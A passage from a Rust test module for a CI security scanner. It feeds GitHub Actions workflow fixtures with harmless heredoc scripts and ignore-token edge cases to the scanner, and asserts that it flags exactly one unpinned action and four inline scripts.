          l18=18
          l19=19
          l20=20
          l21=21
          l22=22
          l23=23
          echo "$l01$l23"
      - name: Line-scoped ignore on 26-line heredoc (must not fall through to shell check)
        run: |
          python3 - <<'PY' # __IGNORE__
          p01 = 1
          p02 = 2
          p03 = 3
          p04 = 4
          p05 = 5
          p06 = 6
          p07 = 7
          p08 = 8
          p09 = 9
          p10 = 10
          p11 = 11
          p12 = 12
          p13 = 13
          p14 = 14
          p15 = 15
          p16 = 16
          p17 = 17
          p18 = 18
          p19 = 19
          p20 = 20
          p21 = 21
          p22 = 22
          p23 = 23
          p24 = 24
          p25 = 25
          print(p01, p25)
          PY
      - run: |
          echo "safe env sibling"
        env:
          TITLE: ${{ github.event.issue.title }}
  run:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4
      - run: echo "job named run is not a step run block"
"#
        .replace("__IGNORE__", &ignore_tok);
        assert!(
            scan_ci_and_containers(".github/workflows/ci.yml", &clean).is_empty(),
            "clean edge cases should produce 0 findings: {:?}",
            scan_ci_and_containers(".github/workflows/ci.yml", &clean)
        );

        let risky = r#"
name: CI
on: [push]
permissions:
  contents: read
jobs:
  run:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: |
          a1 = 1
          a2 = 2
          a3 = 3
          a4 = 4
          a5 = 5
          a6 = 6
          a7 = 7
          a8 = 8
          a9 = 9
          print(a1, a9)
        shell: python
      - name: Backslash heredoc and spoofed ignore inside quotes
        run: | # x__IGNORE__
          python3 - <<\PY
          b1 = 1
          b2 = 2
          b3 = 3
          b4 = 4
          b5 = 5
          b6 = 6
          b7 = 7
          b8 = 8
          b9 = 9
          print(b1, b9)
          PY
      - name: Piped heredoc
        run: |
          cat <<'PY' | python3 -
          c1 = 1
          c2 = 2
          c3 = 3
          c4 = 4
          c5 = 5
          c6 = 6
          c7 = 7
          c8 = 8
          c9 = 9
          print(c1, c9)
          PY
      - name: Unclosed heredoc at EOF
        run: |
          python3 - <<'PY'
          d1 = 1
          d2 = 2
          d3 = 3
          d4 = 4
          d5 = 5
          d6 = 6
          d7 = 7
          d8 = 8
          d9 = 9
          print(d1, d9)
"#
        .replace("__IGNORE__", &ignore_tok);
        let findings = scan_ci_and_containers(".github/workflows/ci.yml", &risky);
        let symbols: Vec<&str> = findings
            .iter()
            .filter_map(|f| f.symbol.as_deref())
            .collect();
        assert_eq!(
            symbols,
            vec![
                "actions/checkout@v4",
                "inline-script",
                "inline-script",
                "inline-script",
                "inline-script",
            ],
            "expected unpinned action + 4 inline-script hits: {findings:?}"
        );
    }
}
